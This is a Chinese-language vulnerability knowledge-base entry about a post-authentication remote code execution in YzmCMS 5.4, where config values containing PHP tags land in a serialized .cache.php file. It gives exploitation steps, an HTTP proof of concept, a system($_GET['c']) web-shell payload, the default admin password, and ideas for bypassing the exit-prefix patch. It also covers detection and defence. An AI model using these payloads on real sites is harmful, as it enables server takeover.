---
id: web-php-rce-serialized-cache-file-embedded-php-tag-exec
title: 配置值进入序列化 PHP 缓存文件：字符串内嵌 <?php ?> 标签被 PHP 解析执行，补丁加 exit 前缀修复
type: scenario
domain: web
path: web/php/rce
technique: serialized-cache-file-embedded-php-tag-execution
tags:
- php
- yzmcms
- cache
- serialize
- php-tag
- config
- admin
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: '5.4'
verification:
  verified_by: V1217
  verified_at: '2026-12-14T05:32:29+08:00'
  notes: 已对照原文与11张截图核对：_fileputcontents的mode=1序列化分支、5.5补丁exit前缀、自定义配置直接insert、configs.cache.php内嵌phpinfo执行(PHP 5.4.45)均一致；默认mode=2不可行的边界已写明；affected_versions=5.4为原文标题明确；未复现
url: /docs/web/php/rce/web-php-rce-serialized-cache-file-embedded-php-tag-exec/
draft: false
kb_aliases:
- 序列化缓存文件 getshell
- PHP 缓存文件内嵌代码
- cache_file _fileputcontents
- YzmCMS 缓存 getshell
- exit 前缀修复
- 配置写入缓存执行
---

## 一句话结论

YzmCMS 的文件缓存类在 `mode=1` 时把数据 `serialize()` 后直接写入 `*.cache.php` 缓存文件；后台「自定义配置」把 POST 值不经过滤插入 `config` 表，`get_config()` 读取配置后调用 `setcache('configs', $configs)` 把整份配置写进缓存。配置值里的 `<?php phpinfo();?>` 会原样出现在序列化字符串中，PHP 解析缓存文件时把字符串内的 `<?php ?>` 当作代码执行；官方补丁在文件头拼接 `<?php exit('NO.'); ?>\n` 让后续内容不再被解析，从反面证明该执行路径成立。

## 原理

- **缓存写入**：`yzmphp/core/class/cache_file.class.php` 的 `_fileputcontents()` 在 `$this->config['mode'] == 1` 时执行 `$contents = serialize($contents)`，随后 `file_put_contents($file, $contents, LOCK_EX)`；缓存文件后缀为 `.cache.php`（默认 `cache/chche_file/`）。
- **数据来源可控**：`common/function/system.func.php` 的 `get_config()` 在缓存缺失时从 `config` 表读取全部启用项，组成数组后 `setcache('configs', $configs)`。后台 `system_manage.class.php` 的 `user_config_add()` 把 POST 的 `name`、`value` 等字段直接 `$config->insert($_POST)`（未传过滤参数），因此配置值可由后台用户任意写入。
- **PHP 解析标签而非结构**：`.cache.php` 是普通 PHP 文件，PHP 解析器按 `<?php ... ?>` 标签扫描源码；序列化串中的文本（`s:...:"<内容>";`）位于标签之外会被当输出，而内容里的 `<?php ... ?>` 会被识别为代码块并执行。序列化格式本身不提供任何隔离。
- **补丁佐证**：5.5 版本在 `serialize($contents)` 前拼接 `"<?php exit('NO.'); ?>\n"`。文件被访问时第一段代码立即 `exit`，后面的序列化内容（包括其中的 PHP 标签）不再被解析——如果原实现不可执行，这个补丁没有意义。
- **前置条件（重要）**：默认安装的 `file_config.mode` 为 `2`，此时走 `else` 分支写成 `<?php\nreturn ".var_export($contents, true).";\n?>`，配置值处于 `var_export` 生成的双引号/单引号字符串字面量内部，不会被当作代码执行。原文的利用需要手动把 `common/config/config.php` 中的 `mode` 改为 `1`（需要文件系统权限），因此该链在默认配置下不可用，原文也评价其“比较鸡肋”，不是当时题目的预期解法。
- **根因**：把用户可控数据以“可被 Web 直接访问并执行的 PHP 文件”形式落地，且仅靠序列化/数组导出包装，未在文件头加退出保护。

## 触发条件

- 目标为 YzmCMS 5.4（未打 5.5 补丁），`cache_type` 为 file 且 `file_config.mode=1`（需修改配置文件，默认是 2）。
- 攻击者拥有后台权限（默认口令 `yzmcms/yzmcms`），可调用「自定义配置」添加配置项。
- 缓存目录位于 Web 根下且 `.cache.php` 可直接访问。
- `get_config()` 被调用（刷新页面即可）触发配置写入缓存。

## 利用步骤

1. 将 `common/config/config.php` 中 `file_config` 的 `mode` 改为 `'1'`（serialize 模式）。
2. 用默认口令登录后台，进入「系统管理 → 自定义配置」，新增配置：名称 `test`，类型文本，值 `<?php phpinfo();?>`（或 `<?php system($_GET['c']);?>`）。
3. 刷新任意页面，触发 `get_config()` → `setcache('configs', $configs)`，配置被序列化写入 `cache/chche_file/configs.cache.php`。
4. 浏览器访问 `http://target/cache/chche_file/configs.cache.php`，文件中的 `<?php ... ?>` 被执行，返回 phpinfo 或命令输出。
5. 若要隐蔽，可写入一句话/命令执行代码并用参数控制。

## PoC

```http
# 1) 后台添加配置（登录后）
POST /admin/system_manage/user_config_add.html HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: <后台会话>

dosubmit=1&name=test&value=<?php phpinfo();?>&fieldtype=textarea&status=1

# 2) 刷新任意页面触发配置缓存，然后直接访问缓存文件
GET /cache/chche_file/configs.cache.php HTTP/1.1
# 响应：phpinfo 页面（原文截图 PHP Version 5.4.45）
```

说明：前提是 `file_config.mode` 已改为 1；默认 mode=2 时配置值位于 `var_export` 的字符串字面量中，不会执行。原文以 phpinfo 截图证明。

## 变体与关联

- 同层缓存写入 RCE：[[web-php-rce-phpcms-block-template-cache-write-include]]（模板内容写缓存后立即 include）、[[web-php-rce-wuzhicms-ueditor-cache-write-include]]（缓存文件写入后包含）、[[web-php-rce-frphp-cms-sqli-upload-whitelist-cache-php]]（上传白名单写入缓存 PHP）。
- 相邻：[[web-php-rce-pbootcms-html-cache-poisoning-rce]]（缓存投毒 RCE）、[[web-php-rce-tp5-cms-debug-config-write-return-expression-append-bypass]]（配置文件 return 表达式追加）。
- 变体：缓存文件名/路径可控时可直接选可访问路径；数据源换成其它用户可控配置、模板、日志；若缓存文件头已有 `exit`，需寻找可绕过前缀的解析差异（如短标签、编码）。
- 边界：默认 `mode=2`（var_export 字符串化）不执行内嵌标签；缓存目录不在 Web 根或禁止直接访问；补丁加了 `exit` 前缀；缓存文件扩展名非 PHP 时失效。

## 检测与防御

- 缓存文件不要使用可执行扩展名，或统一在文件头加 `<?php exit; ?>` 保护（补丁思路）；更彻底的是把缓存移出 Web 根目录。
- 配置/缓存数据落地前过滤 `<?php`、`<?=` 等标签；后台配置写入做类型与字符白名单，不直接 `insert($_POST)`。
- 缓存目录禁止 Web 直接访问（Nginx/Apache 规则），敏感目录最小权限。
- 检测：Web 根下缓存目录出现可访问的 `.php` 缓存请求；缓存文件内容包含 PHP 标签或 `eval`/`system` 等关键字；配置文件 `mode` 被非运维修改；后台新增配置值含代码特征。
